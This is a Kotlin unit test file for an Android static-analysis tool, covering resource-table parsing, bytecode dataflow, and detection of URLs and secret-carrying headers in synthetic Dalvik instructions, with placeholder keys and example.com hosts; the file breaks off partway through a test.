package com.droidprobe.app.analysis

import com.android.tools.smali.dexlib2.AccessFlags
import com.android.tools.smali.dexlib2.AnnotationVisibility
import com.android.tools.smali.dexlib2.Opcode
import com.android.tools.smali.dexlib2.Opcodes
import com.android.tools.smali.dexlib2.dexbacked.DexBackedClassDef
import com.android.tools.smali.dexlib2.dexbacked.DexBackedDexFile
import com.android.tools.smali.dexlib2.iface.ClassDef
import com.android.tools.smali.dexlib2.immutable.ImmutableAnnotation
import com.android.tools.smali.dexlib2.immutable.ImmutableAnnotationElement
import com.android.tools.smali.dexlib2.immutable.ImmutableClassDef
import com.android.tools.smali.dexlib2.immutable.ImmutableExceptionHandler
import com.android.tools.smali.dexlib2.immutable.ImmutableField
import com.android.tools.smali.dexlib2.immutable.ImmutableMethod
import com.android.tools.smali.dexlib2.immutable.ImmutableMethodImplementation
import com.android.tools.smali.dexlib2.immutable.ImmutableMethodParameter
import com.android.tools.smali.dexlib2.immutable.ImmutableTryBlock
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableArrayPayload
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction10t
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction10x
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction11n
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction11x
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction12x
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction21c
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction21s
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction21t
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction22b
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction22c
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction22s
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction22t
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction22x
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction23x
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction31i
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction31t
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction35c
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction3rc
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableInstruction51l
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutablePackedSwitchPayload
import com.android.tools.smali.dexlib2.immutable.instruction.ImmutableSwitchElement
import com.android.tools.smali.dexlib2.immutable.reference.ImmutableFieldReference
import com.android.tools.smali.dexlib2.immutable.reference.ImmutableMethodReference
import com.android.tools.smali.dexlib2.immutable.reference.ImmutableStringReference
import com.android.tools.smali.dexlib2.immutable.reference.ImmutableTypeReference
import com.android.tools.smali.dexlib2.immutable.value.ImmutableStringEncodedValue
import com.android.tools.smali.dexlib2.writer.io.MemoryDataStore
import com.android.tools.smali.dexlib2.writer.pool.DexPool
import com.droidprobe.app.analysis.dex.ComponentAccessAnalyzer
import com.droidprobe.app.analysis.dex.ContentProviderCallExtractor
import com.droidprobe.app.analysis.dex.CryptoFlowAnalyzer
import com.droidprobe.app.analysis.dex.DeepBytecodeSecurityAnalyzer
import com.droidprobe.app.analysis.dex.DexUtils
import com.droidprobe.app.analysis.dex.DynamicReceiverExtractor
import com.droidprobe.app.analysis.dex.FileProviderExtractor
import com.droidprobe.app.analysis.dex.IntentExtraExtractor
import com.droidprobe.app.analysis.dex.InterproceduralTaintEngine
import com.droidprobe.app.analysis.dex.LayoutInputAnalyzer
import com.droidprobe.app.analysis.dex.MethodCFG
import com.droidprobe.app.analysis.dex.MethodContext
import com.droidprobe.app.analysis.dex.OrderedBroadcastExtractor
import com.droidprobe.app.analysis.dex.SecurityPatternDetector
import com.droidprobe.app.analysis.dex.SensitiveStringFlowAnalyzer
import com.droidprobe.app.analysis.dex.UriPatternExtractor
import com.droidprobe.app.analysis.dex.UrlExtractor
import com.droidprobe.app.analysis.dex.WebViewBridgeExtractor
import com.droidprobe.app.analysis.manifest.BinaryManifestParser
import com.droidprobe.app.data.model.ApiEndpoint
import com.droidprobe.app.data.model.ContentProviderInfo
import com.droidprobe.app.data.model.CrossAppSummary
import com.droidprobe.app.data.model.DexAnalysis
import com.droidprobe.app.data.model.DiscoveryMethod
import com.droidprobe.app.data.model.DiscoveryParameter
import com.droidprobe.app.data.model.DynamicReceiverInfo
import com.droidprobe.app.data.model.ExportedComponent
import com.droidprobe.app.data.model.FileProviderInfo
import com.droidprobe.app.data.model.IntentFilterInfo
import com.droidprobe.app.data.model.IntentInfo
import com.droidprobe.app.data.model.ManifestAnalysis
import com.droidprobe.app.data.model.OutgoingIntentInfo
import com.droidprobe.app.data.model.PathPermissionInfo
import com.droidprobe.app.data.model.ProviderComponent
import com.droidprobe.app.data.model.WebViewBridgeInfo
import com.droidprobe.app.interaction.ApiSpecFetcher
import com.droidprobe.app.ui.fileprovider.FileProviderViewModel
import com.google.common.truth.Truth.assertThat
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.io.File
import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * Focused unit tests covering binary resource parsing (ArscParser / AxmlParser),
 * MethodCFG dataflow & reaching defs, SecurityPatternDetector CFG register taint,
 * SecurityAnalyzer rules, FileProviderViewModel root matching, BinaryManifestParser,
 * and ApiSpecFetcher request construction.
 */
class LearningUpgradesUnitTest {

    // ==================== ArscParser ====================

    @Test
    fun `ArscParser decodes standard 32-bit entries and prefers default locale`() {
        val bytes = buildSyntheticArsc(
            globalStrings = listOf("res/zz.xml", "https://demo.firebaseio.com", "https://fr.example.com"),
            typeNames = listOf("xml", "string"),
            keyNames = listOf("file_paths", "firebase_database_url"),
            types = listOf(
                // typeId=1 ("xml"), default config, entry 0 -> "res/zz.xml"
                TypeSpec(typeId = 1, flags = 0, language = "", entries = listOf(EntrySpec(0, 0, TYPE_STRING, 0))),
                // typeId=2 ("string"), French locale comes FIRST
                TypeSpec(typeId = 2, flags = 0, language = "fr", entries = listOf(EntrySpec(0, 1, TYPE_STRING, 2))),
                // typeId=2 ("string"), default locale comes SECOND -> must win over French
                TypeSpec(typeId = 2, flags = 0, language = "", entries = listOf(EntrySpec(0, 1, TYPE_STRING, 1)))
            )
        )

        val arsc = ArscParser.parse(bytes)
        assertThat(arsc.idToString[0x7f010000]).isEqualTo("res/zz.xml")
        assertThat(arsc.resolveReference("@0x7f010000")).isEqualTo("res/zz.xml")
        assertThat(arsc.idToString[0x7f020000]).isEqualTo("https://demo.firebaseio.com")
        assertThat(arsc.namedStrings["firebase_database_url"]).isEqualTo("https://demo.firebaseio.com")
    }

    @Test
    fun `ArscParser decodes FLAG_OFFSET16 and Android 14 compact entries`() {
        val bytes = buildSyntheticArsc(
            globalStrings = listOf("res/h2.xml", "AIzaSyCompactKeyTestValue00000000000000"),
            typeNames = listOf("xml", "string"),
            keyNames = listOf("provider_paths", "google_api_key"),
            types = listOf(
                // FLAG_OFFSET16 (0x02) + compact entry (FLAG_COMPACT = 0x0008)
                TypeSpec(
                    typeId = 1,
                    flags = 0x02,
                    language = "",
                    entries = listOf(EntrySpec(0, 0, TYPE_STRING, 0, compact = true))
                ),
                // FLAG_SPARSE (0x01) + compact entry at non-zero entry index 5
                TypeSpec(
                    typeId = 2,
                    flags = 0x01,
                    language = "",
                    entries = listOf(EntrySpec(5, 1, TYPE_STRING, 1, compact = true))
                )
            )
        )

        val arsc = ArscParser.parse(bytes)
        assertThat(arsc.idToString[0x7f010000]).isEqualTo("res/h2.xml")
        assertThat(arsc.idToString[0x7f020005]).isEqualTo("AIzaSyCompactKeyTestValue00000000000000")
        assertThat(arsc.namedStrings["google_api_key"]).isEqualTo("AIzaSyCompactKeyTestValue00000000000000")
    }

    @Test
    fun `ArscParser resolves chained TYPE_REFERENCE and guards cycles`() {
        val bytes = buildSyntheticArsc(
            globalStrings = listOf("res/actual.xml"),
            typeNames = listOf("xml"),
            keyNames = listOf("real", "alias", "cycle_a", "cycle_b"),
            types = listOf(
                TypeSpec(
                    typeId = 1,
                    flags = 0,
                    language = "",
                    entries = listOf(
                        EntrySpec(0, 0, TYPE_STRING, 0),
                        EntrySpec(1, 1, TYPE_REFERENCE, 0x7f010000),
                        EntrySpec(2, 2, TYPE_REFERENCE, 0x7f010003),
                        EntrySpec(3, 3, TYPE_REFERENCE, 0x7f010002)
                    )
                )
            )
        )

        val arsc = ArscParser.parse(bytes)
        assertThat(arsc.resolveReference("@0x7f010001")).isEqualTo("res/actual.xml")
        assertThat(arsc.resolveReference("@0x7f010002")).isNull()
    }

    @Test
    fun `ArscParser and AxmlParser safely reject truncated or corrupt input`() {
        assertThat(ArscParser.parse(ByteArray(0)).idToString).isEmpty()
        assertThat(ArscParser.parse(byteArrayOf(0x02, 0x00, 0x0C, 0x00, 0xFF.toByte(), 0x7F)).idToString).isEmpty()

        val axml = AxmlParser()
        assertThat(axml.parse(ByteArray(0))).isNull()
        assertThat(axml.parse(byteArrayOf(0x00, 0x00, 0x08, 0x00, 0x08, 0x00, 0x00, 0x00))).isNull()
        assertThat(axml.parse(byteArrayOf(0x03, 0x00, 0x08, 0x00, 0x00, 0x10, 0x00, 0x00))).isEmpty()
        assertThat(axml.parseIfContainsAny(byteArrayOf(0x03, 0x00, 0x08, 0x00), setOf("files-path"))).isNull()
    }

    // ==================== MethodCFG ====================

    @Test
    fun `MethodCFG propagates MOVE_OBJECT and invalidates both registers on wide write`() {
        val instructions = listOf(
            // 0: const-string v0, "first"
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("first")),
            // 1: const-string v1, "second"
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("second")),
            // 2: move-object v2, v0   -> v2 = "first"
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 2, 0),
            // 3: const-wide v0, 42L -> writes wide pair (v0, v1)! Must kill BOTH v0 and v1, keep v2
            ImmutableInstruction51l(Opcode.CONST_WIDE, 0, 42L),
            // 4: return-void
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val states = MethodCFG(instructions).computeStringRegisters()
        assertThat(states[3]).containsEntry(0, "first")
        assertThat(states[3]).containsEntry(1, "second")
        assertThat(states[3]).containsEntry(2, "first")
        assertThat(states[4]).doesNotContainKey(0)
        assertThat(states[4]).doesNotContainKey(1)
        assertThat(states[4]).containsEntry(2, "first")
    }

    @Test
    fun `MethodCFG must-agree merge retains agreeing strings and drops conflicting strings`() {
        val instructions = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("shared")),
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction21t(Opcode.IF_EQZ, 2, 5),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("branchA")),
            ImmutableInstruction10t(Opcode.GOTO, 3),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("branchB")),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val states = MethodCFG(instructions).computeStringRegisters()
        assertThat(states[6]).containsEntry(0, "shared")
        assertThat(states[6]).doesNotContainKey(1)
    }

    @Test
    fun `MethodCFG computeIntRegisters tracks moves, wide writes, and branch merges`() {
        // idx 0 (addr 0, 1u): const/4 v0, 7
        // idx 1 (addr 1, 2u): const/16 v1, 42
        // idx 2 (addr 3, 1u): move v2, v1             -> v2 = 42
        // idx 3 (addr 4, 2u): if-eqz v0, +5 -> addr 9 (idx 6)
        // idx 4 (addr 6, 2u): const/16 v3, 100
        // idx 5 (addr 8, 1u): goto +3 -> addr 11 (idx 7)
        // idx 6 (addr 9, 2u): const/16 v3, 200
        // idx 7 (addr 11, 5u): const-wide v0, 99L     -> kills (v0, v1)
        // idx 8 (addr 16, 1u): return-void
        val instructions = listOf(
            ImmutableInstruction11n(Opcode.CONST_4, 0, 7),
            ImmutableInstruction21s(Opcode.CONST_16, 1, 42),
            ImmutableInstruction12x(Opcode.MOVE, 2, 1),
            ImmutableInstruction21t(Opcode.IF_EQZ, 0, 5),
            ImmutableInstruction21s(Opcode.CONST_16, 3, 100),
            ImmutableInstruction10t(Opcode.GOTO, 3),
            ImmutableInstruction21s(Opcode.CONST_16, 3, 200),
            ImmutableInstruction51l(Opcode.CONST_WIDE, 0, 99L),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val ints = MethodCFG(instructions).computeIntRegisters()
        // At merge point idx 7 (before const-wide): v0=7, v1=42, v2=42, v3 dropped (100 != 200)
        assertThat(ints[7]).containsEntry(0, 7)
        assertThat(ints[7]).containsEntry(1, 42)
        assertThat(ints[7]).containsEntry(2, 42)
        assertThat(ints[7]).doesNotContainKey(3)
        // After const-wide v0, 99L: v0=99 (low int) and v1 killed, v2 preserved
        assertThat(ints[8]).containsEntry(0, 99)
        assertThat(ints[8]).doesNotContainKey(1)
        assertThat(ints[8]).containsEntry(2, 42)
    }

    @Test
    fun `MethodCFG findReachingDefs traces across branches and move-object aliases`() {
        // idx 0 (addr 0, 1u): const/4 v5, 0
        // idx 1 (addr 1, 2u): if-eqz v5, +5 -> addr 6 (idx 4)
        // idx 2 (addr 3, 2u): const-string v0, "left"
        // idx 3 (addr 5, 1u): goto +3 -> addr 8 (idx 5)
        // idx 4 (addr 6, 2u): const-string v0, "right"
        // idx 5 (addr 8, 1u): move-object v1, v0
        // idx 6 (addr 9, 1u): return-void
        val instructions = listOf(
            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
            ImmutableInstruction21t(Opcode.IF_EQZ, 5, 5),
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("left")),
            ImmutableInstruction10t(Opcode.GOTO, 3),
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("right")),
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 1, 0),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val defs = MethodCFG(instructions).findReachingDefs(6, 1)
        assertThat(defs).containsExactly(2, 4)
    }

    @Test
    fun `MethodCFG preserves string register and reaching defs across CHECK_CAST`() {
        val instructions = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("hello")),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Ljava/lang/CharSequence;")),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val strings = cfg.computeStringRegisters()
        assertThat(strings[2]).containsEntry(0, "hello")
        assertThat(cfg.findReachingDefs(2, 0)).containsExactly(0)
    }

    @Test
    fun `DexUtils detectUriMatcherDispatch traces moved match register and excludes convergence tail`() {
        val matchRef = ImmutableMethodReference(
            "Landroid/content/UriMatcher;", "match",
            listOf("Landroid/net/Uri;"), "I"
        )
        // idx 0 (addr 0, 3u): invoke-virtual {v5, v6}, UriMatcher.match(Uri)I
        // idx 1 (addr 3, 1u): move-result v0
        // idx 2 (addr 4, 1u): move v4, v0
        // idx 3 (addr 5, 1u): const/4 v1, 1
        // idx 4 (addr 6, 2u): if-ne v4, v1, +5 -> addr 11 (idx 7)
        // idx 5 (addr 8, 2u): const-string v2, "col_a"      (match code 1)
        // idx 6 (addr 10, 1u): goto +6 -> addr 16 (idx 10)
        // idx 7 (addr 11, 1u): const/4 v1, 2
        // idx 8 (addr 12, 2u): if-ne v4, v1, +4 -> addr 16 (idx 10)
        // idx 9 (addr 14, 2u): const-string v2, "col_b"     (match code 2)
        // idx 10 (addr 16, 2u): const-string v3, "shared_tail"
        // idx 11 (addr 18, 1u): return-void
        val instructions = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 6, 0, 0, 0, matchRef),
            ImmutableInstruction11x(Opcode.MOVE_RESULT, 0),
            ImmutableInstruction12x(Opcode.MOVE, 4, 0),
            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
            ImmutableInstruction22t(Opcode.IF_NE, 4, 1, 5),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("col_a")),
            ImmutableInstruction10t(Opcode.GOTO, 6),
            ImmutableInstruction11n(Opcode.CONST_4, 1, 2),
            ImmutableInstruction22t(Opcode.IF_NE, 4, 1, 4),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("col_b")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("shared_tail")),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val dispatch = DexUtils.detectUriMatcherDispatch(instructions, cfg)
        assertThat(dispatch).isNotNull()
        assertThat(dispatch!!.matchCodesAt(5)).containsExactly(1)
        assertThat(dispatch.matchCodesAt(9)).containsExactly(2)
        assertThat(dispatch.matchCodesAt(10)).isEmpty()
    }

    // ==================== SensitiveStringFlowAnalyzer ====================

    @Test
    fun `SensitiveStringFlowAnalyzer scopes URLs to tainted sink receiver and survives CHECK_CAST`() {
        val builderInit = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "<init>", emptyList(), "V"
        )
        val builderUrl = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "url",
            listOf("Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )
        val builderAddHeader = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "addHeader",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )
        val secret = "sk_live_test_1234567890"
        val instructions = listOf(
            // Builder 1: payments URL + tainted header after CHECK_CAST
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, builderInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("https://payments.example.com/v1/charge")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, builderUrl),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("X-Api-Key")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference(secret)),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 3, ImmutableTypeReference("Ljava/lang/String;")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 2, 3, 0, 0, builderAddHeader),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            // Builder 2: unrelated telemetry URL in the same method (must NOT be associated!)
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 4, 0, 0, 0, 0, builderInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("https://telemetry.example.com/ping")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 5, 0, 0, 0, builderUrl),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val result = mutableMapOf<String, MutableSet<String>>()
        SensitiveStringFlowAnalyzer(testEngine()).analyzeMethod(
            instructions = instructions,
            tryBlocks = null,
            sensitiveValues = setOf(secret),
            result = result
        )

        assertThat(result[secret]).containsExactly("https://payments.example.com/v1/charge")
    }

    @Test
    fun `SensitiveStringFlowAnalyzer links parameter builder and URL openConnection after CHECK_CAST`() {
        val builderUrl = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "url",
            listOf("Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )
        val builderAddHeader = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "addHeader",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )
        val urlInit = ImmutableMethodReference(
            "Ljava/net/URL;", "<init>", listOf("Ljava/lang/String;"), "V"
        )
        val openConn = ImmutableMethodReference(
            "Ljava/net/URL;", "openConnection", emptyList(), "Ljava/net/URLConnection;"
        )
        val setReqProp = ImmutableMethodReference(
            "Ljava/net/HttpURLConnection;", "setRequestProperty",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )
        val secretA = "tok_param_builder_secret"
        val secretB = "tok_url_conn_secret"
        val instructions = listOf(
            // Parameter-passed builder in v7: addHeader BEFORE url()
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Authorization")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference(secretA)),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 7, 1, 2, 0, 0, builderAddHeader),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 7),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("https://api.example.com/orders")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 3, 0, 0, 0, builderUrl),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 7),
            // Separate HttpURLConnection in v4 -> openConnection -> CHECK_CAST -> setRequestProperty
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Ljava/net/URL;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("https://upload.example.com/blob")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 4, 5, 0, 0, 0, urlInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, openConn),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 4, ImmutableTypeReference("Ljava/net/HttpURLConnection;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference(secretB)),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 1, 6, 0, 0, setReqProp),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val result = mutableMapOf<String, MutableSet<String>>()
        SensitiveStringFlowAnalyzer(testEngine()).analyzeMethod(
            instructions = instructions,
            tryBlocks = null,
            sensitiveValues = setOf(secretA, secretB),
            result = result
        )

        assertThat(result[secretA]).containsExactly("https://api.example.com/orders")
        assertThat(result[secretB]).containsExactly("https://upload.example.com/blob")
    }

    // ==================== UrlExtractor (R8 Loop-Aware Fingerprinting) ====================

    @Test
    fun `UrlExtractor fingerprints obfuscated Retrofit annotations inside a loop with scheduled const`() {
        val parseHttpMethodAndPath = ImmutableMethodReference(
            "Lo/RF;", "a",
            listOf("Ljava/lang/String;", "Ljava/lang/String;", "Z"), "V"
        )
        // Loop over annotations with a const/4 scheduled between instance-of and if-eqz,
        // plus a loop back-edge (idx 10 -> idx 0) that previously wiped trueReach - falseReach.
        val instructions = listOf(
            // idx 0 (addr 0, 2u): instance-of v1, v5, Lo/GetAnno;
            ImmutableInstruction22c(Opcode.INSTANCE_OF, 1, 5, ImmutableTypeReference("Lo/GetAnno;")),
            // idx 1 (addr 2, 1u): const/4 v4, 0
            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
            // idx 2 (addr 3, 2u): if-eqz v1, +8 -> addr 11 (idx 6)
            ImmutableInstruction21t(Opcode.IF_EQZ, 1, 8),
            // idx 3 (addr 5, 2u): const-string v2, "GET"
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("GET")),
            // idx 4 (addr 7, 3u): invoke-direct {v0, v2, v3, v4}, parseHttpMethodAndPath
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 4, 0, 2, 3, 4, 0, parseHttpMethodAndPath),
            // idx 5 (addr 10, 1u): goto +10 -> addr 20 (idx 10)
            ImmutableInstruction10t(Opcode.GOTO, 10),
            // idx 6 (addr 11, 2u): instance-of v1, v5, Lo/PostAnno;
            ImmutableInstruction22c(Opcode.INSTANCE_OF, 1, 5, ImmutableTypeReference("Lo/PostAnno;")),
            // idx 7 (addr 13, 2u): if-eqz v1, +7 -> addr 20 (idx 10)
            ImmutableInstruction21t(Opcode.IF_EQZ, 1, 7),
            // idx 8 (addr 15, 2u): const-string v2, "POST"
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("POST")),
            // idx 9 (addr 17, 3u): invoke-direct {v0, v2, v3, v4}, parseHttpMethodAndPath
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 4, 0, 2, 3, 4, 0, parseHttpMethodAndPath),
            // idx 10 (addr 20, 2u): if-nez v6, -20 -> addr 0 (loop back-edge!)
            ImmutableInstruction21t(Opcode.IF_NEZ, 6, -20),
            // idx 11 (addr 22, 1u): return-void
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val extractor = UrlExtractor(testEngine())
        extractor.fingerprintRetrofitAnnotationsFromMethod(
            ImmutableMethodImplementation(7, instructions, emptyList(), emptyList())
        )

        val discovered = extractor.getRetrofitAnnotationsSnapshot()
        assertThat(discovered).containsEntry("Lo/GetAnno;", "GET")
        assertThat(discovered).containsEntry("Lo/PostAnno;", "POST")
    }

    @Test
    fun `UrlExtractor scopes OkHttp verbs and headers per Request Builder object`() {
        val builderInit = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "<init>", emptyList(), "V")
        val builderUrl = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "url",
            listOf("Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )
        val builderGet = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "get", emptyList(), "Lokhttp3/Request\$Builder;"
        )
        val builderPost = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "post",
            listOf("Lokhttp3/RequestBody;"), "Lokhttp3/Request\$Builder;"
        )
        val builderAddHeader = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "addHeader",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )

        val instructions = listOf(
            // Builder 1: GET https://public.example.com/status + Accept header
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, builderInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("https://public.example.com/status")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, builderUrl),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, builderGet),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("Accept")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("application/json")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 2, 3, 0, 0, builderAddHeader),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            // Builder 2: POST https://admin.example.com/delete + Authorization header
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 4, 0, 0, 0, 0, builderInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("https://admin.example.com/delete")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 5, 0, 0, 0, builderUrl),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 6, 0, 0, 0, builderPost),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("Authorization")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("Bearer tok")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 2, 3, 0, 0, builderAddHeader),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val extractor = UrlExtractor(testEngine())
        extractor.processOkHttpCalls(instructions, cfg, cfg.computeStringRegisters(), "Lcom/example/Net;")
        val byUrl = extractor.getResults().associateBy { it.fullUrl }

        val pub = byUrl["https://public.example.com/status"]!!
        assertThat(pub.httpMethod).isEqualTo("GET")
        assertThat(pub.hasBody).isFalse()
        assertThat(pub.headerParams).containsExactly("Accept")

        val adm = byUrl["https://admin.example.com/delete"]!!
        assertThat(adm.httpMethod).isEqualTo("POST")
        assertThat(adm.hasBody).isTrue()
        assertThat(adm.headerParams).containsExactly("Authorization")
    }

    @Test
    fun `UrlExtractor scopes HttpURLConnection verbs and headers per URL instance`() {
        val urlInit = ImmutableMethodReference("Ljava/net/URL;", "<init>", listOf("Ljava/lang/String;"), "V")
        val openConn = ImmutableMethodReference("Ljava/net/URL;", "openConnection", emptyList(), "Ljava/net/URLConnection;")
        val setMethod = ImmutableMethodReference("Ljava/net/HttpURLConnection;", "setRequestMethod", listOf("Ljava/lang/String;"), "V")
